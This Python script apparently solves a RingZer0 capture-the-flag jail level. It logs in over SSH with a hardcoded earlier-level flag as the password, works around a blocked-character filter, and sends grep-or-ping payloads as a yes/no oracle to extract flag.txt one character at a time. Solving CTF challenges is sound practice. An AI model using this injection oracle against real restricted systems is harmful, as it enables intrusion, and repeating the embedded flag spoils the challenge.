#!/usr/bin/env python3
import os
import re
import string
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10221
USER = "level4"
PASSWORD = "FLAG-s9wXyc9WKx1X6N9G68fCR0M78sx09D3j"
ALNUM = string.ascii_uppercase + string.digits
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def connect():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=12,
        auth_timeout=12,
        banner_timeout=12,
    )
    chan = client.invoke_shell(term="vt100", width=120, height=40)
    end = time.time() + 3.0
    text = ""
    while time.time() < end and "Your input:" not in text:
        while chan.recv_ready():
            text += chan.recv(8192).decode("utf-8", "replace")
        time.sleep(0.05)
    while chan.recv_ready():
        chan.recv(8192)
    return client, chan


def allowed_pattern(prefix, extra=""):
    # For case-sensitive tests, blocked lowercase letters cannot appear in jail
    # input. A dot preserves alignment and still matches the known fixed flag.
    out = []
    for ch in prefix + extra:
        if ch in "bdksc":
            out.append(".")
        else:
            out.append(ch)
    return "".join(out)


def query(pattern, ignore_case=True, timeout=0.85):
    opt = "-i " if ignore_case else ""
    payload = f"grep {opt}^{pattern} flag.txt||ping 127.0.0.1"
    if re.search(r"[bdksc'/<>&$]", payload):
        raise ValueError(f"payload has blocked char: {payload!r}")
    client, chan = connect()
    chan.send(payload + "\n")
    end = time.time() + timeout
    text = ""
    matched = False
    while time.time() < end:
        while chan.recv_ready():
            text += chan.recv(8192).decode("utf-8", "replace")
            if payload in text and "Command executed" in text.split(payload, 1)[-1]:
                matched = True
                break
        if matched:
            break
        time.sleep(0.03)
    chan.close()
    client.close()
    return matched, text, payload


def group_expr(chars):
    chars = "".join(chars)
    return "[" + re.escape(chars) + "]"


def recover_upper_equiv(prefix):
    candidates = list(ALNUM)
    while len(candidates) > 1:
        mid = (len(candidates) + 1) // 2
        left = candidates[:mid]
        pat = prefix.upper() + group_expr(left)
        ok, _, _ = query(pat, ignore_case=True)
        if ok:
            candidates = left
        else:
            candidates = candidates[mid:]
    return candidates[0]


def recover_case(prefix, upper_ch):
    if upper_ch in string.digits:
        return upper_ch
    pat_upper = allowed_pattern(prefix, upper_ch)
    ok, _, _ = query(pat_upper, ignore_case=False)
    if ok:
        return upper_ch
    return upper_ch.lower()


def can_extend(prefix):
    pat = prefix.upper() + group_expr(ALNUM)
    ok, _, _ = query(pat, ignore_case=True, timeout=0.75)
    return ok


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    prefix = "FLAG-"
    print(f"NONCE={nonce}")
    print(f"START={prefix}")
    while len(prefix) < 80 and can_extend(prefix):
        upper_ch = recover_upper_equiv(prefix)
        ch = recover_case(prefix, upper_ch)
        prefix += ch
        print(f"PROGRESS={prefix}", flush=True)
    print(f"LEVEL4_FLAG={prefix}")
    print(f"NONCE_ECHO={nonce}")
    return 0 if FLAG_RE.fullmatch(prefix) else 1


if __name__ == "__main__":
    raise SystemExit(main())
